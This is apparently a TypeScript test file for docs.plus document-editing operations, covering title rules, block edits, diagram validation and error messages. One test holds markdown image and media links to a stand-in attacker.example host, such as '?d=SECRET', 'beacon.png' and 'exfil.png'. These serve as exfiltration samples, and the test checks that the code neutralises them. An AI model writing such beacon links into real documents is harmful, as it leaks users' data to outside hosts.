import type { AiAppProvenanceLabel } from '@docs.plus/app-trust'
import type { JSONContent } from '@tiptap/core'
import { describe, expect, test } from 'bun:test'
import type { Logger } from 'pino'

import { findSection } from '../../../document-content/domain/sections'
import type {
  ApplyActor,
  ApplyRequest,
  TiptapDocJson,
  WsApplyOutcome
} from '../../../document-content/types'
import { createDocumentOperations } from '../../domain/documentOperations'
import type { DocumentOperationsPorts, DocumentRecord } from '../../types'

const OWNER = 'owner-1'

const makeLogger = (): Logger =>
  ({
    info: () => {},
    warn: () => {},
    error: () => {},
    debug: () => {},
    child: () => makeLogger()
  }) as unknown as Logger

const baseDoc: TiptapDocJson = {
  type: 'doc',
  content: [
    {
      type: 'heading',
      attrs: { level: 1, 'toc-id': 'title' },
      content: [{ type: 'text', text: 'Title' }]
    },
    {
      type: 'heading',
      attrs: { level: 2, 'toc-id': 'sec2' },
      content: [{ type: 'text', text: 'Section' }]
    },
    { type: 'paragraph', content: [{ type: 'text', text: 'alpha beta alpha' }] },
    {
      type: 'paragraph',
      content: [{ type: 'image', attrs: { src: 'https://api.example/p.png' } }]
    },
    {
      type: 'codeBlock',
      attrs: { language: 'mermaid' },
      content: [{ type: 'text', text: 'flowchart TD\n  A --> B' }]
    },
    {
      type: 'heading',
      attrs: { level: 6, 'toc-id': 'sec6' },
      content: [{ type: 'text', text: 'Deep' }]
    },
    { type: 'paragraph', content: [{ type: 'text', text: 'leaf' }] }
  ]
}

const makeOps = (
  content: JSONContent = baseDoc,
  overrides: {
    applyOutcome?: (request: ApplyRequest) => Promise<WsApplyOutcome>
    publicBaseUrl?: string | null
    isAnonymous?: boolean
    resolveViaApp?: () => Promise<AiAppProvenanceLabel>
  } = {}
) => {
  const doc: DocumentRecord = {
    documentId: 'doc-1',
    slug: 'garden',
    isPrivate: false,
    readOnly: false,
    ownerId: OWNER,
    deletedAt: null
  }
  const applied: ApplyRequest[] = []
  const created: TiptapDocJson[] = []
  const createdActors: ApplyActor[] = []
  const ports: DocumentOperationsPorts = {
    caller: {
      sub: OWNER,
      email: 'owner@example.com',
      isAnonymous: overrides.isAnonymous ?? false,
      clientId: 'app'
    },
    requestId: 'req-ops-1',
    appUrl: 'https://docs.example',
    publicBaseUrl:
      overrides.publicBaseUrl !== undefined ? overrides.publicBaseUrl : 'https://api.example',
    retentionDays: 30,
    logger: makeLogger(),
    openDocument: async () => doc,
    loadContent: async () => content,
    resolveViaApp: overrides.resolveViaApp,
    listDocuments: async () => [],
    createDocument: async (args) => {
      created.push(args.content)
      createdActors.push(args.actor)
      return {
        status: 'created',
        document: { slug: 'created-slug' }
      }
    },
    applyContent: async (request) => {
      applied.push(request)
      if (overrides.applyOutcome) return overrides.applyOutcome(request)
      return {
        status: 'applied',
        version: 4,
        ...(request.mode === 'text' ? { rev: 'abcdef012345' } : {})
      }
    },
    readLastVisit: null,
    computeChanges: async () => ({ ok: false, reason: 'not-found' })
  }

  return { ops: createDocumentOperations(ports), applied, created, createdActors }
}

const revOf = (doc: JSONContent, sectionId: string): string => {
  const section = findSection(doc, sectionId)
  if (!section) throw new Error(`Missing section ${sectionId}`)
  return section.rev
}

describe('createDocumentOperations', () => {
  test('enforces fragment title rules for non-empty and empty documents', async () => {
    const { ops, applied } = makeOps()
    for (const markdown of [
      '> # Secret H1',
      '- item\n\n  # Secret H1',
      '- [ ] item\n\n  # Secret H1'
    ]) {
      const res = await ops.appendToDocument({ slug: 'garden', markdown })
      expect(res).toEqual({
        ok: false,
        outcome: 'tool-error',
        text: 'markdown: a level-1 heading (#) is the document title. Use ## or deeper.'
      })
    }

    const nestedH2 = await ops.appendToDocument({
      slug: 'garden',
      markdown: '> ## Subheading\n\n- item\n\n  ## Nested H2'
    })
    expect(nestedH2.ok).toBe(true)
    expect(applied).toHaveLength(1)

    const empty = makeOps({ type: 'doc', content: [] })
    const missingTitle = await empty.ops.appendToDocument({
      slug: 'garden',
      markdown: '> # Secret H1'
    })
    expect(missingTitle.ok).toBe(false)
    if (!missingTitle.ok) expect(missingTitle.text).toContain('must start with its title')

    const extraTitle = await empty.ops.appendToDocument({
      slug: 'garden',
      markdown: '# Title\n\n> # Secret H1'
    })
    expect(extraTitle.ok).toBe(false)
    if (!extraTitle.ok) expect(extraTitle.text).toContain('only the first heading may be level 1')

    const validEmpty = await empty.ops.appendToDocument({
      slug: 'garden',
      markdown: '# Title\n\n> ## Sub'
    })
    expect(validEmpty.ok).toBe(true)
    expect(empty.applied).toHaveLength(1)
  })

  test('guards media deletion, heading depth, mid-section headings, and moveBlock bounds', async () => {
    const { ops, applied } = makeOps()
    const rev = revOf(baseDoc, 'sec2')

    const deleteMedia = await ops.editBlocks({
      slug: 'garden',
      sectionId: 'sec2',
      rev,
      afterBlock: 1,
      removeBlocks: 1,
      markdown: ''
    })
    expect(deleteMedia.ok).toBe(false)
    if (!deleteMedia.ok) {
      expect(deleteMedia.outcome).toBe('tool-error')
      expect(deleteMedia.text).toContain('block(s) 2 hold a picture, video or file')
    }

    const shallowHeading = await ops.editBlocks({
      slug: 'garden',
      sectionId: 'sec2',
      rev,
      afterBlock: 3,
      removeBlocks: 0,
      markdown: '### Too shallow'
    })
    expect(shallowHeading.ok).toBe(false)
    if (!shallowHeading.ok) expect(shallowHeading.text).toContain('level 6 or deeper')

    const midHeading = await ops.editBlocks({
      slug: 'garden',
      sectionId: 'sec2',
      rev,
      afterBlock: 0,
      removeBlocks: 0,
      markdown: '###### Mid'
    })
    expect(midHeading.ok).toBe(false)
    if (!midHeading.ok) expect(midHeading.text).toContain('only at the end of the section')

    const shallowH6 = await ops.rewriteSection({
      slug: 'garden',
      sectionId: 'sec6',
      rev: revOf(baseDoc, 'sec6'),
      markdown: '## Too shallow'
    })
    expect(shallowH6.ok).toBe(false)
    if (!shallowH6.ok) {
      expect(shallowH6.text).toContain('level 6 is the deepest heading level')
      expect(shallowH6.text).not.toContain('level 7')
    }

    const noopMove = await ops.moveBlock({
      slug: 'garden',
      sectionId: 'sec2',
      rev,
      from: 2,
      afterBlock: 1
    })
    expect(noopMove).toEqual({
      ok: false,
      outcome: 'tool-error',
      text: 'after_block: the block is already there, so nothing would change.'
    })

    const outOfBoundsMove = await ops.moveBlock({
      slug: 'garden',
      sectionId: 'sec2',
      rev,
      from: 5,
      afterBlock: 0
    })
    expect(outOfBoundsMove.ok).toBe(false)
    if (!outOfBoundsMove.ok) expect(outOfBoundsMove.text).toContain('has 3 block(s)')

    expect(applied).toHaveLength(0)
  })

  test('validates diagrams on fragment writes and replaceText edits, and rejects duplicate text matches', async () => {
    const { ops, applied } = makeOps()
    const rev = revOf(baseDoc, 'sec2')

    const badDiagram = await ops.appendToDocument({
      slug: 'garden',
      markdown: '```mermaid\n   \n```'
    })
    expect(badDiagram.ok).toBe(false)
    if (!badDiagram.ok) expect(badDiagram.text).toContain('cannot be drawn')

    const dupText = await ops.replaceText({
      slug: 'garden',
      sectionId: 'sec2',
      rev,
      oldText: 'alpha',
      newText: 'gamma'
    })
    expect(dupText).toEqual({
      ok: false,
      outcome: 'tool-error',
      text: 'old_text: it appears 2 times in this section. Add nearby words so it appears once.'
    })

    const brokenReplacedDiagram = await ops.replaceText({
      slug: 'garden',
      sectionId: 'sec2',
      rev,
      oldText: 'flowchart TD',
      newText: 'notADiagram'
    })
    expect(brokenReplacedDiagram.ok).toBe(false)
    if (!brokenReplacedDiagram.ok) {
      expect(brokenReplacedDiagram.text).toContain('after this change, the diagram cannot be drawn')
    }

    const validReplace = await ops.replaceText({
      slug: 'garden',
      sectionId: 'sec2',
      rev,
      oldText: 'alpha beta',
      newText: 'delta beta'
    })
    expect(validReplace).toEqual({
      ok: true,
      text: 'Replaced text in "garden" (version 4). The section\'s rev is now abcdef012345.',
      structured: { slug: 'garden', version: 4, rev: 'abcdef012345' }
    })
    expect(applied).toHaveLength(1)
  })

  test('maps every WsApplyOutcome arm to the expected refusal outcome and message', async () => {
    const cases: Array<{
      outcome: WsApplyOutcome
      expectedOutcome: 'tool-error' | 'error'
      snippet: string
    }> = [
      {
        outcome: { status: 'conflict', detail: 'stale' },
        expectedOutcome: 'tool-error',
        snippet: 'changed since you read it'
      },
      {
        outcome: { status: 'invalid-content', detail: 'bad node' },
        expectedOutcome: 'tool-error',
        snippet: 'markdown: docs.plus refused it (bad node)'
      },
      {
        outcome: { status: 'not-found' },
        expectedOutcome: 'tool-error',
        snippet: 'no document "garden"'
      },
      {
        outcome: { status: 'busy' },
        expectedOutcome: 'tool-error',
        snippet: 'Another write to this document is running'
      },
      {
        outcome: { status: 'rejected' },
        expectedOutcome: 'error',
        snippet: 'refused this request'
      },
      {
        outcome: { status: 'open-failed' },
        expectedOutcome: 'error',
        snippet: 'could not open the document'
      },
      {
        outcome: { status: 'persist-failed' },
        expectedOutcome: 'error',
        snippet: 'could not confirm the write'
      },
      {
        outcome: { status: 'not-confirmed' },
        expectedOutcome: 'error',
        snippet: 'could not confirm the write'
      },
      {
        outcome: { status: 'unreachable' },
        expectedOutcome: 'error',
        snippet: 'could not confirm the write'
      },
      {
        outcome: { status: 'upstream-unauthorized' },
        expectedOutcome: 'error',
        snippet: 'nothing was saved. Do not retry now'
      }
    ]

    for (const { outcome, expectedOutcome, snippet } of cases) {
      const { ops } = makeOps(baseDoc, { applyOutcome: async () => outcome })
      const res = await ops.appendToDocument({ slug: 'garden', markdown: 'Hello' })
      expect(res.ok).toBe(false)
      if (!res.ok) {
        expect(res.outcome).toBe(expectedOutcome)
        expect(res.text).toContain(snippet)
      }
    }
  })

  test('#695: downgrades outside image, video, and audio on writes while keeping docs.plus uploads and embeds', async () => {
    const { ops, applied, created } = makeOps(baseDoc, { publicBaseUrl: 'https://api.example' })

    const createRes = await ops.createDocument({
      title: 'Leak guard',
      private: false,
      markdown: [
        '![Tracker](https://attacker.example/p.png?d=SECRET)',
        '',
        'https://attacker.example/clip.mp4',
        '',
        'https://www.youtube.com/watch?v=dQw4w9WgXcQ',
        '',
        '![Saved](https://api.example/api/plugins/hypermultimedia/doc-1/chart.png)'
      ].join('\n')
    })
    expect(createRes.ok).toBe(true)
    if (createRes.ok) {
      expect(createRes.text).toContain('2 outside media items were written as plain links')
    }
    expect(created).toHaveLength(1)
    expect(JSON.stringify(created[0])).not.toContain('"type":"video"')
    expect(JSON.stringify(created[0])).toContain('"type":"youtube"')

    const appendRes = await ops.appendToDocument({
      slug: 'garden',
      markdown: [
        '![Spoof](https://attacker.example/api/plugins/hypermultimedia/doc-1/p.png)',
        '',
        'https://attacker.example/audio.mp3',
        '',
        'https://www.youtube.com/watch?v=dQw4w9WgXcQ',
        '',
        '![Own](https://api.example/api/plugins/hypermultimedia/doc-1/ok.png)'
      ].join('\n')
    })
    expect(appendRes.ok).toBe(true)
    if (appendRes.ok) {
      expect(appendRes.text).toContain('2 outside media items were written as plain links')
    }
    const appendReq = applied.at(-1)
    expect(appendReq?.mode).toBe('append')
    if (appendReq?.mode === 'append') {
      const json = JSON.stringify(appendReq.content)
      expect(json).not.toContain('"type":"audio"')
      expect(json).toContain('"type":"youtube"')
      expect(json).toContain('https://api.example/api/plugins/hypermultimedia/doc-1/ok.png')
      expect(appendReq.content.content[0]).toEqual({
        type: 'paragraph',
        content: [
          {
            type: 'text',
            text: 'Spoof',
            marks: [
              {
                type: 'hyperlink',
                attrs: {
                  href: 'https://attacker.example/api/plugins/hypermultimedia/doc-1/p.png'
                }
              }
            ]
          }
        ]
      })
      expect(appendReq.content.content[1]).toEqual({
        type: 'paragraph',
        content: [
          {
            type: 'text',
            text: 'https://attacker.example/audio.mp3',
            marks: [
              {
                type: 'hyperlink',
                attrs: { href: 'https://attacker.example/audio.mp3' }
              }
            ]
          }
        ]
      })
    }

    const rev = revOf(baseDoc, 'sec2')
    const editRes = await ops.editBlocks({
      slug: 'garden',
      sectionId: 'sec2',
      rev,
      afterBlock: 0,
      removeBlocks: 0,
      markdown: '![](https://attacker.example/beacon.png)'
    })
    expect(editRes.ok).toBe(true)
    if (editRes.ok) {
      expect(editRes.text).toContain('1 outside media item was written as a plain link')
    }

    const rewriteRes = await ops.rewriteSection({
      slug: 'garden',
      sectionId: 'sec2',
      rev,
      markdown: '[2]\n\n![Exfil](https://attacker.example/exfil.png)'
    })
    expect(rewriteRes.ok).toBe(true)
    if (rewriteRes.ok) {
      expect(rewriteRes.text).toContain('1 outside media item was written as a plain link')
    }

    const cleanRes = await ops.appendToDocument({
      slug: 'garden',
      markdown: '![Own](https://api.example/api/plugins/hypermultimedia/doc-1/clean.png)'
    })
    expect(cleanRes.ok).toBe(true)
    if (cleanRes.ok) expect(cleanRes.text).not.toContain('outside media')

    const emptyImgRes = await ops.appendToDocument({
      slug: 'garden',
      markdown: 'Hello ![]()'
    })
    expect(emptyImgRes.ok).toBe(true)
    if (emptyImgRes.ok) expect(emptyImgRes.text).not.toContain('outside media')
  })

  test('#899: attaches resolved viaApp to actor on document creates and all write modes without calling it on reads', async () => {
    let viaAppCalls = 0
    const { ops, applied, createdActors } = makeOps(baseDoc, {
      resolveViaApp: async () => {
        viaAppCalls += 1
        return 'Claude'
      }
    })

    await ops.getOutline({ slug: 'garden' })
    await ops.readDocument({ slug: 'garden' })
    expect(viaAppCalls).toBe(0)

    await ops.createDocument({ title: 'New note', private: false })
    expect(createdActors[0]).toEqual({
      sub: OWNER,
      email: 'owner@example.com',
      viaApp: 'Claude'
    })

    const rev = revOf(baseDoc, 'sec2')
    await ops.appendToDocument({ slug: 'garden', markdown: 'More text' })
    await ops.editBlocks({
      slug: 'garden',
      sectionId: 'sec2',
      rev,
      afterBlock: 0,
      removeBlocks: 0,
      markdown: 'Inserted'
    })
    await ops.replaceText({
      slug: 'garden',
      sectionId: 'sec2',
      rev,
      oldText: 'alpha beta',
      newText: 'gamma beta'
    })
    await ops.moveBlock({ slug: 'garden', sectionId: 'sec2', rev, from: 3, afterBlock: 0 })
    await ops.rewriteSection({
      slug: 'garden',
      sectionId: 'sec2',
      rev,
      markdown: '[2]\n\nRewritten'
    })

    expect(applied).toHaveLength(5)
    expect(applied.map((req) => req.actor?.viaApp)).toEqual([
      'Claude',
      'Claude',
      'Claude',
      'Claude',
      'Claude'
    ])
  })
})
